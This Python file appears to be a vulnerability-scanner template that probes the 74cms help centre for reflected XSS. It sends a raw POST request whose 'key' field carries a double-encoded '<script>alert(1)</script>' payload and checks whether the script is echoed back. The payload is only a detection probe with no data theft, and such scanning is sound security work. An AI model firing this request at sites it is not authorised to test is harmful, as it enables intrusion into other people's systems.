# -*- coding: utf-8 -*-
# POC: 骑士cms帮助中心反射型xss  [severity: medium]
# 源文件: 74cms-help-reflective-xss.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '74cms-help-reflective-xss',
 'info': {'name': '骑士cms帮助中心反射型xss',
          'author': 'Master先生',
          'severity': 'medium',
          'reference': ['https://www.freebuf.com/vuls/284537.html'],
          'tags': '74cms,xss'},
 'requests': [{'raw': ['POST /index.php?m=&c=help&a=help_list HTTP/1.1\n'
                       'Host: {{Hostname}}\n'
                       'Content-Length: 132\n'
                       'Cache-Control: max-age=0\n'
                       'Upgrade-Insecure-Requests: 1\n'
                       'Origin: {{Hostname}}\n'
                       'Content-Type: application/x-www-form-urlencoded\n'
                       'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/87.0.4280.66 Safari/537.36\n'
                       'Accept: '
                       'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9\n'
                       'Referer: {{Hostname}}\n'
                       'Accept-Encoding: gzip, deflate\n'
                       'Accept-Language: zh-CN,zh;q=0.9\n'
                       'Cookie: PHPSESSID=3a4cb8a5ff50c4d8e95b7b2b7fa52905; think_language=zh-CN; '
                       'think_template=default\n'
                       'Connection: close\n'
                       '\n'
                       'key=%253cscript%253ealert%25281%2529%253c%252fscript%253e&__hash__=3d816226814ccf6613b2d889acfba46e_d5b018c01c169358a2fb3cd2f112e52d\n'],
               'req-condition': True,
               'matchers': [{'type': 'dsl',
                             'dsl': ['status_code==200',
                                     "contains((body), '<script>alert(1)</script>')"],
                             'condition': 'and'}]}]}
